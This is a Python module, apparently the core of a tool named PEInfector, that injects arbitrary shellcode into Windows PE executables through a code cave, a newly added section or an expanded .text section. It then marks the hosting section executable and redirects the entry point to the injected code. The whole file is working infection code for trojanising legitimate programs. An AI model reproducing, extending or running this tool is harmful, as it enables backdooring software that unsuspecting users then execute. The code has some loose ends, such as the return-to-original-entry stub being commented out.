"""Core PE infection logic.

Injects shellcode into a PE file via an existing code cave, a newly added
section, or by overwriting/expanding the ``.text`` section, then redirects
the entry point through the shellcode.
"""

from __future__ import annotations

import os
import struct
from os import PathLike

import pefile

from .constants import (
    DATA_DIRECTORY_OFFSET,
    DEFAULT_FILE_ALIGNMENT,
    FILE_HEADER_NUMBER_OF_SECTIONS,
    INJECTION_SIZE_SLACK,
    NEW_SECTION_CHARACTERISTICS,
    OPT_HEADER_ADDRESS_OF_ENTRY_POINT,
    OPT_HEADER_SIZE_OF_CODE,
    OPT_HEADER_SIZE_OF_HEADERS,
    OPT_HEADER_SIZE_OF_IMAGE,
    PE_SIGNATURE_SIZE,
    SECTION_HEADER_CHARACTERISTICS,
    SECTION_HEADER_POINTER_TO_RAW_DATA,
    SECTION_HEADER_SIZE,
    SECTION_HEADER_SIZE_OF_RAW_DATA,
    SECTION_HEADER_VIRTUAL_ADDRESS,
    SECTION_HEADER_VIRTUAL_SIZE,
    MachineType,
    SectionCharacteristics,
)
from .log import log
from .models import CodeCave, InjectionMethod, PEInfectorError

U32 = struct.Struct("<I")


def align(value: int, alignment: int) -> int:
    """Round ``value`` up to the next multiple of ``alignment``."""
    return ((value + alignment - 1) // alignment) * alignment


def _section_name(section: pefile.SectionStructure) -> str:
    """Decode a section name, stripping trailing NUL padding."""
    return section.Name.decode("utf-8", errors="ignore").rstrip("\x00")


class PEInfector:
    """Injects shellcode into a PE file and redirects its entry point."""

    MIN_CAVE_SIZE = 64
    FILE_ALIGNMENT_FALLBACK = DEFAULT_FILE_ALIGNMENT

    def __init__(self, target_path: str | PathLike[str]) -> None:
        self.target_path = os.fspath(target_path)
        self.pe: pefile.PE
        self.raw_data: bytearray
        self.shellcode: bytes | None = None
        self.is_64bit = False
        self.original_entry_point = 0
        self.new_entry_point = 0
        self.image_base = 0
        self.injection_method: str | None = None

        self._load_pe()

    # ------------------------------------------------------------------
    # Header offset helpers
    # ------------------------------------------------------------------

    @property
    def _optional_header_offset(self) -> int:
        """File offset of IMAGE_OPTIONAL_HEADER."""
        return self.pe.DOS_HEADER.e_lfanew + PE_SIGNATURE_SIZE + 20  # FILE_HEADER_SIZE

    @property
    def _section_table_offset(self) -> int:
        """File offset of the first IMAGE_SECTION_HEADER."""
        return self._optional_header_offset + self.pe.FILE_HEADER.SizeOfOptionalHeader

    def _section_header_offset(self, index: int) -> int:
        """File offset of the section header at ``index``."""
        return self._section_table_offset + index * SECTION_HEADER_SIZE

    def _read_u32(self, offset: int) -> int:
        return U32.unpack_from(self.raw_data, offset)[0]

    def _write_u32(self, offset: int, value: int) -> None:
        U32.pack_into(self.raw_data, offset, value)

    def _reparse(self) -> None:
        """Re-parse ``raw_data`` so ``self.pe`` reflects on-disk changes."""
        self.pe = pefile.PE(data=bytes(self.raw_data))

    # ------------------------------------------------------------------
    # Loading
    # ------------------------------------------------------------------

    def _load_pe(self) -> None:
        """Read the target file and parse its PE headers."""
        log(f"\n[*] Loading PE file: {self.target_path}")

        if not os.path.exists(self.target_path):
            raise PEInfectorError(f"File not found: {self.target_path}")

        with open(self.target_path, "rb") as f:
            self.raw_data = bytearray(f.read())

        self._reparse()

        machine = self.pe.FILE_HEADER.Machine
        if machine == MachineType.AMD64:
            self.is_64bit = True
            log("[*] Architecture: x64 (64-bit)")
        elif machine == MachineType.I386:
            self.is_64bit = False
            log("[*] Architecture: x86 (32-bit)")
        else:
            raise PEInfectorError(f"Unsupported architecture: {hex(machine)}")

        self.original_entry_point = self.pe.OPTIONAL_HEADER.AddressOfEntryPoint
        self.image_base = self.pe.OPTIONAL_HEADER.ImageBase

        log(f"[*] Image Base: {hex(self.image_base)}")
        log(f"[*] Original Entry Point (RVA): {hex(self.original_entry_point)}")
        log(f"[*] Section count: {self.pe.FILE_HEADER.NumberOfSections}")

    # ------------------------------------------------------------------
    # Shellcode
    # ------------------------------------------------------------------

    def set_shellcode(self, shellcode: bytes) -> None:
        """Attach raw shellcode bytes to be injected."""
        self.shellcode = shellcode
        log(f"[*] Shellcode loaded: {len(shellcode)} bytes")

    def load_shellcode_file(self, path: str | PathLike[str]) -> None:
        """Read raw shellcode from a file."""
        with open(path, "rb") as f:
            self.shellcode = f.read()
        log(f"[*] Shellcode loaded: {len(self.shellcode)} bytes")

    # ------------------------------------------------------------------
    # Analysis
    # ------------------------------------------------------------------

    def analyze_sections(self) -> None:
        """Print an overview table of the target's sections."""
        log("\n" + "=" * 70)
        log("SECTION ANALYSIS")
        log("=" * 70)

        log(f"\n{'Name':<10} {'VirtAddr':<12} {'VirtSize':<12} {'RawSize':<12} {'Flags'}")
        log("-" * 60)

        for section in self.pe.sections:
            name = _section_name(section)
            flags = ""
            chars = SectionCharacteristics(section.Characteristics)
            if chars & SectionCharacteristics.MEM_EXECUTE:
                flags += "X"
            if chars & SectionCharacteristics.MEM_READ:
                flags += "R"
            if chars & SectionCharacteristics.MEM_WRITE:
                flags += "W"

            log(
                f"{name:<10} {hex(section.VirtualAddress):<12} "
                f"{hex(section.Misc_VirtualSize):<12} {hex(section.SizeOfRawData):<12} "
                f"{flags}"
            )

    # ------------------------------------------------------------------
    # Injection target selection
    # ------------------------------------------------------------------

    def find_code_caves(self) -> list[CodeCave]:
        """Find padding code caves (raw size > virtual size) in executable
        sections large enough to hold the shellcode."""
        caves = []
        required_size = (
            len(self.shellcode) + INJECTION_SIZE_SLACK if self.shellcode else self.MIN_CAVE_SIZE
        )

        for section in self.pe.sections:
            is_executable = section.Characteristics & SectionCharacteristics.MEM_EXECUTE
            is_code = section.Characteristics & SectionCharacteristics.TYPE_CODE

            if not (is_executable or is_code):
                continue

            raw_size = section.SizeOfRawData
            virt_size = section.Misc_VirtualSize

            if raw_size > virt_size:
                padding_size = raw_size - virt_size

                if padding_size >= required_size:
                    caves.append(
                        CodeCave(
                            section_name=_section_name(section),
                            rva=section.VirtualAddress + virt_size,
                            file_offset=section.PointerToRawData + virt_size,
                            size=padding_size,
                            section=section,
                        )
                    )

        caves.sort(key=lambda c: c.size, reverse=True)
        return caves

    def _find_usable_cave(self, required_size: int) -> CodeCave | None:
        """Return the largest code cave that fits the payload, if any."""
        for cave in self.find_code_caves():
            if cave.size >= required_size:
                log(f"\n[+] Code cave found: {cave.section_name}")
                log(f"    RVA: {hex(cave.rva)}")
                log(f"    Size: {cave.size} bytes")
                return cave
        return None

    def add_section(self, name: str = ".shell", size: int = 0x1000) -> CodeCave:
        """Append a new executable section and return it as an injection target."""
        log(f"\n[*] Adding new section: {name}")

        last_section = self.pe.sections[-1]
        section_alignment = self.pe.OPTIONAL_HEADER.SectionAlignment
        file_alignment = self.pe.OPTIONAL_HEADER.FileAlignment
        num_sections = self.pe.FILE_HEADER.NumberOfSections
        section_table_end = self._section_table_offset + num_sections * SECTION_HEADER_SIZE

        # Find the first raw data offset so we know how much header padding exists.
        first_raw_offsets = [s.PointerToRawData for s in self.pe.sections if s.PointerToRawData > 0]
        first_raw_offset = min(first_raw_offsets) if first_raw_offsets else section_table_end

        if first_raw_offset < section_table_end:
            raise PEInfectorError(
                "Malformed PE: first section raw data starts before the section table ends"
            )

        # If there isn't room for a new section header, expand the header area.
        available = first_raw_offset - section_table_end
        if available < SECTION_HEADER_SIZE:
            needed = align(SECTION_HEADER_SIZE - available, file_alignment)
            log(f"[*] Expanding header area by {needed} bytes to fit new section header")

            # Insert padding before the first section's raw data. This shifts
            # all raw data down without touching the headers.
            self.raw_data[first_raw_offset:first_raw_offset] = b"\x00" * needed

            # Update SizeOfHeaders (same offset for PE32 and PE32+).
            size_of_headers_offset = self._optional_header_offset + OPT_HEADER_SIZE_OF_HEADERS
            old_size_of_headers = self._read_u32(size_of_headers_offset)
            self._write_u32(
                size_of_headers_offset,
                align(old_size_of_headers + needed, file_alignment),
            )

            # Re-parse so the section objects reflect the new raw-data offsets.
            self._reparse()
            first_raw_offset += needed

        new_va = align(
            last_section.VirtualAddress + last_section.Misc_VirtualSize, section_alignment
        )
        new_raw_ptr = align(len(self.raw_data), file_alignment)
        aligned_size = align(size, file_alignment)

        # Build the 40-byte section header.
        section_header = bytearray(SECTION_HEADER_SIZE)
        section_header[0:8] = name.encode("utf-8")[:8].ljust(8, b"\x00")
        struct.pack_into("<I", section_header, SECTION_HEADER_VIRTUAL_SIZE, aligned_size)
        struct.pack_into("<I", section_header, SECTION_HEADER_VIRTUAL_ADDRESS, new_va)
        struct.pack_into("<I", section_header, SECTION_HEADER_SIZE_OF_RAW_DATA, aligned_size)
        struct.pack_into("<I", section_header, SECTION_HEADER_POINTER_TO_RAW_DATA, new_raw_ptr)
        struct.pack_into(
            "<I", section_header, SECTION_HEADER_CHARACTERISTICS, NEW_SECTION_CHARACTERISTICS
        )

        # Write section header into the header padding.
        self.raw_data[section_table_end : section_table_end + SECTION_HEADER_SIZE] = section_header

        # Append section raw data at the end of the file.
        padding_needed = new_raw_ptr - len(self.raw_data)
        if padding_needed > 0:
            self.raw_data.extend(b"\x00" * padding_needed)
        self.raw_data.extend(b"\x00" * aligned_size)

        # Update the file header (section count) and SizeOfImage.
        num_sections_offset = (
            self.pe.DOS_HEADER.e_lfanew + PE_SIGNATURE_SIZE + FILE_HEADER_NUMBER_OF_SECTIONS
        )
        struct.pack_into("<H", self.raw_data, num_sections_offset, num_sections + 1)

        new_size_of_image = align(new_va + aligned_size, section_alignment)
        self._write_u32(
            self._optional_header_offset + OPT_HEADER_SIZE_OF_IMAGE, new_size_of_image
        )

        self._reparse()

        log(f"[+] Section added: {name} @ {hex(new_va)} (file offset {hex(new_raw_ptr)})")

        return CodeCave(
            section_name=name,
            rva=new_va,
            file_offset=new_raw_ptr,
            size=aligned_size,
            type="new_section",
        )

    def _get_text_section(self, size: int = 0x1000) -> CodeCave:
        """Return the .text section as an injection target, expanding it on
        disk (and shifting later sections) when necessary."""
        section_alignment = self.pe.OPTIONAL_HEADER.SectionAlignment
        file_alignment = self.pe.OPTIONAL_HEADER.FileAlignment

        text_idx = next(
            (i for i, s in enumerate(self.pe.sections) if _section_name(s) == ".text"), None
        )
        if text_idx is None:
            raise PEInfectorError(".text section not found")

        text_section = self.pe.sections[text_idx]

        # Required size in both virtual and raw terms.
        required_virt = align(size, section_alignment)
        required_raw = align(size, file_alignment)

        new_virt_size = max(text_section.Misc_VirtualSize, required_virt)
        new_raw_size = max(text_section.SizeOfRawData, required_raw)

        aligned_old_virt = align(text_section.Misc_VirtualSize, section_alignment)
        aligned_new_virt = align(new_virt_size, section_alignment)
        virt_increase = aligned_new_virt - aligned_old_virt
        raw_increase = new_raw_size - text_section.SizeOfRawData

        # Only modify layout if .text must actually grow.
        if raw_increase > 0 or virt_increase > 0:
            log("\n[+] Expanding .text to fit payload")
            log(f"    Raw increase:  +{raw_increase} bytes")
            log(f"    Virtual increase: +{virt_increase} bytes")

            if raw_increase > 0:
                insert_offset = text_section.PointerToRawData + text_section.SizeOfRawData
                self.raw_data[insert_offset:insert_offset] = b"\x00" * raw_increase
                log(f"    Inserted padding at file offset {hex(insert_offset)}")

            # Update the .text section header (name, addresses and
            # characteristics are preserved).
            text_header_offset = self._section_header_offset(text_idx)
            self._write_u32(text_header_offset + SECTION_HEADER_VIRTUAL_SIZE, new_virt_size)
            self._write_u32(text_header_offset + SECTION_HEADER_SIZE_OF_RAW_DATA, new_raw_size)

            # Shift every section that comes after .text.
            for i in range(text_idx + 1, len(self.pe.sections)):
                section = self.pe.sections[i]
                header_offset = self._section_header_offset(i)
                self._write_u32(
                    header_offset + SECTION_HEADER_VIRTUAL_ADDRESS,
                    section.VirtualAddress + virt_increase,
                )
                if raw_increase > 0:
                    self._write_u32(
                        header_offset + SECTION_HEADER_POINTER_TO_RAW_DATA,
                        section.PointerToRawData + raw_increase,
                    )

            # SizeOfImage must cover the new highest virtual address.
            if virt_increase > 0:
                size_of_image_offset = self._optional_header_offset + OPT_HEADER_SIZE_OF_IMAGE
                self._write_u32(
                    size_of_image_offset, self._read_u32(size_of_image_offset) + virt_increase
                )

            # SizeOfCode should reflect the larger .text contribution.
            if raw_increase > 0:
                size_of_code_offset = self._optional_header_offset + OPT_HEADER_SIZE_OF_CODE
                self._write_u32(
                    size_of_code_offset, self._read_u32(size_of_code_offset) + raw_increase
                )

            # Data directories that point into shifted sections need their
            # RVAs updated.
            if virt_increase > 0:
                data_dir_offset = self._optional_header_offset + DATA_DIRECTORY_OFFSET[
                    64 if self.is_64bit else 32
                ]
                num_data_dirs = self.pe.OPTIONAL_HEADER.NumberOfRvaAndSizes
                for dir_idx in range(num_data_dirs):
                    entry_offset = data_dir_offset + dir_idx * 8
                    dir_rva = self._read_u32(entry_offset)
                    if dir_rva == 0:
                        continue
                    for section in self.pe.sections[text_idx + 1 :]:
                        sec_start = section.VirtualAddress
                        sec_end = section.VirtualAddress + max(
                            section.Misc_VirtualSize, section.SizeOfRawData
                        )
                        if sec_start <= dir_rva < sec_end:
                            self._write_u32(entry_offset, dir_rva + virt_increase)
                            break

            # Re-parse so the rest of the code works with the new layout.
            self._reparse()
            text_section = self.pe.sections[text_idx]

        log("\n[+] .text section found")
        log(f"\n[+] .text SizeOfRawData: {text_section.SizeOfRawData}")
        log(f"\n[+] .text PointerToRawData: {text_section.PointerToRawData}")

        return CodeCave(
            section_name=".text",
            rva=text_section.VirtualAddress,
            file_offset=text_section.PointerToRawData,
            size=text_section.SizeOfRawData,
            type="overwrite",
            section=text_section,
        )

    def _select_target(self, method: InjectionMethod) -> CodeCave:
        """Pick where to inject, according to the requested method."""
        required_size = len(self.shellcode) + INJECTION_SIZE_SLACK  # type: ignore[arg-type]

        if method is InjectionMethod.AUTO:
            cave = self._find_usable_cave(required_size)
            if cave is not None:
                self.injection_method = "code_cave"
                return cave

        if method in (InjectionMethod.AUTO, InjectionMethod.SECTION):
            log("\n[*] Code cave not found, adding new section...")
            self.injection_method = "new_section"
            return self.add_section(
                name=".data1",
                size=align(required_size, self.FILE_ALIGNMENT_FALLBACK),
            )

        if method is InjectionMethod.OVERWRITE:
            log("\n[*] Overwriting .text section...")
            self.injection_method = "code_cave"
            return self._get_text_section(
                size=align(required_size, self.FILE_ALIGNMENT_FALLBACK)
            )

        raise PEInfectorError("No suitable space found for injection!")

    # ------------------------------------------------------------------
    # Stub
    # ------------------------------------------------------------------

    @staticmethod
    def _stub_sizes(is_64bit: bool) -> tuple[int, int]:
        """Return ``(start_size, end_size)`` of the architecture stub."""
        return (1, 1) if is_64bit else (2, 7)

    def _build_stub(self, jmp_offset: int) -> tuple[bytes, bytes]:
        """Build the stub that wraps the shellcode for this architecture.

        The x86 stub preserves registers/flags and jumps back to the original
        entry point. The x64 stub is currently a pair of NOPs (see project
        notes); the computed ``jmp_offset`` is unused there.
        """
        if self.is_64bit:
            return b"\x90", b"\x90"
        stub_start = bytes([0x60, 0x9C])  # PUSHAD, PUSHFD
        stub_end = bytes([0x9D, 0x61, 0xE9]) + struct.pack(  # POPFD, POPAD, JMP
            "<i", jmp_offset
        )
        return stub_start, stub_end

    # ------------------------------------------------------------------
    # Injection
    # ------------------------------------------------------------------

    def inject(self, method: InjectionMethod = InjectionMethod.AUTO) -> None:
        """Inject the loaded shellcode and redirect the entry point."""
        if not self.shellcode:
            raise PEInfectorError("Shellcode not loaded!")

        log("\n" + "=" * 70)
        log("INJECTION")
        log("=" * 70)

        target = self._select_target(method)
        shellcode_rva = target.rva
        shellcode_file_offset = target.file_offset

        # Calculate the relative JMP back to the original entry point.
        stub_start_len, stub_end_len = self._stub_sizes(self.is_64bit)
        jmp_instruction_rva = (
            shellcode_rva + stub_start_len + len(self.shellcode) + (stub_end_len - 4)
        )
        jmp_offset = self.original_entry_point - (jmp_instruction_rva + 4)

        stub_start, stub_end = self._build_stub(jmp_offset)
        #payload = stub_start + self.shellcode + stub_end
        payload = self.shellcode

        log(f"\n[*] Payload: {len(payload)} bytes")
        log(f"    Stub start: {len(stub_start)} bytes")
        log(f"    Shellcode: {len(self.shellcode)} bytes")
        log(f"    Stub end: {len(stub_end)} bytes")

        self.raw_data[
            shellcode_file_offset : shellcode_file_offset + len(payload)
        ] = payload

        self._make_section_executable(target)
        self._update_entry_point(shellcode_rva)

        log("\n[*] Entry Point modified:")
        log(f"    Old: {hex(self.original_entry_point)} -> New: {hex(self.new_entry_point)}")

        self._reparse()

        # Validate structural integrity before declaring success.
        self.validate()

        log("\n[+] Injection completed!")

    def _make_section_executable(self, target: CodeCave) -> None:
        """Set EXECUTE|READ on the section hosting the injected code."""
        section = target.section
        if section is None:
            return

        original_chars = section.Characteristics
        new_chars = (
            original_chars
            | SectionCharacteristics.MEM_EXECUTE
            | SectionCharacteristics.MEM_READ
        )

        if original_chars != new_chars:
            for i, sec in enumerate(self.pe.sections):
                if sec.VirtualAddress == section.VirtualAddress:
                    self._write_u32(
                        self._section_header_offset(i) + SECTION_HEADER_CHARACTERISTICS,
                        new_chars,
                    )
                    break

    def _update_entry_point(self, rva: int) -> None:
        """Point AddressOfEntryPoint at the injected shellcode."""
        self.new_entry_point = rva
        self._write_u32(
            self._optional_header_offset + OPT_HEADER_ADDRESS_OF_ENTRY_POINT,
            self.new_entry_point,
        )

    # ------------------------------------------------------------------
    # Validation
    # ------------------------------------------------------------------

    def validate(self) -> None:
        """Validate the modified PE structure.

        Raises:
            PEInfectorError: If any structural check fails.
        """
        try:
            pe = pefile.PE(data=bytes(self.raw_data))
        except pefile.PEFormatError as e:
            raise PEInfectorError(f"Modified PE is invalid: {e}") from e

        self._check_has_sections(pe)
        self._check_entry_point_in_section(pe)
        self._check_no_virtual_overlap(pe)
        self._check_raw_layout(pe)
        self._check_size_of_image(pe)

    @staticmethod
    def _check_has_sections(pe: pefile.PE) -> None:
        if pe.FILE_HEADER.NumberOfSections < 1:
            raise PEInfectorError("Modified PE has no sections")

    @staticmethod
    def _check_entry_point_in_section(pe: pefile.PE) -> None:
        ep = pe.OPTIONAL_HEADER.AddressOfEntryPoint
        for section in pe.sections:
            sec_start = section.VirtualAddress
            sec_size = max(section.Misc_VirtualSize, section.SizeOfRawData)
            sec_end = section.VirtualAddress + sec_size
            if sec_start <= ep < sec_end:
                return
        raise PEInfectorError(f"Entry point {hex(ep)} does not fall within any section")

    @staticmethod
    def _check_no_virtual_overlap(pe: pefile.PE) -> None:
        for i, s1 in enumerate(pe.sections):
            for s2 in pe.sections[i + 1 :]:
                s1_start = s1.VirtualAddress
                s1_end = s1.VirtualAddress + s1.Misc_VirtualSize
                s2_start = s2.VirtualAddress
                s2_end = s2.VirtualAddress + s2.Misc_VirtualSize
                if s1_start < s2_end and s2_start < s1_end:
                    raise PEInfectorError(
                        f"Overlapping sections: {s1.Name!r} and {s2.Name!r}"
                    )

    def _check_raw_layout(self, pe: pefile.PE) -> None:
        file_len = len(self.raw_data)
        sorted_by_raw = sorted(pe.sections, key=lambda s: s.PointerToRawData)
        for i, section in enumerate(sorted_by_raw):
            raw_start = section.PointerToRawData
            raw_end = raw_start + section.SizeOfRawData
            if raw_start == 0 and section.SizeOfRawData == 0:
                continue
            if raw_start < 0 or raw_end > file_len:
                raise PEInfectorError(
                    f"Section {section.Name!r} raw range {hex(raw_start)}-{hex(raw_end)} "
                    f"exceeds file length {hex(file_len)}"
                )
            if i > 0:
                prev = sorted_by_raw[i - 1]
                prev_end = prev.PointerToRawData + prev.SizeOfRawData
                if section.PointerToRawData < prev_end:
                    raise PEInfectorError(
                        f"On-disk overlap: {prev.Name!r} ends at {hex(prev_end)} "
                        f"but {section.Name!r} starts at {hex(raw_start)}"
                    )

    @staticmethod
    def _check_size_of_image(pe: pefile.PE) -> None:
        highest_va = 0
        for section in pe.sections:
            sec_end = align(
                section.VirtualAddress + section.Misc_VirtualSize,
                pe.OPTIONAL_HEADER.SectionAlignment,
            )
            if sec_end > highest_va:
                highest_va = sec_end
        if pe.OPTIONAL_HEADER.SizeOfImage < highest_va:
            raise PEInfectorError(
                f"SizeOfImage {hex(pe.OPTIONAL_HEADER.SizeOfImage)} is smaller than "
                f"highest section VA {hex(highest_va)}"
            )

    # ------------------------------------------------------------------
    # Output
    # ------------------------------------------------------------------

    def save(self, output_path: str | PathLike[str]) -> str:
        """Write the modified PE to disk and return the path."""
        with open(output_path, "wb") as f:
            f.write(bytes(self.raw_data))

        log(f"\n[+] Saved: {output_path}")
        log(f"[+] Size: {os.path.getsize(output_path)} bytes")
        return os.fspath(output_path)
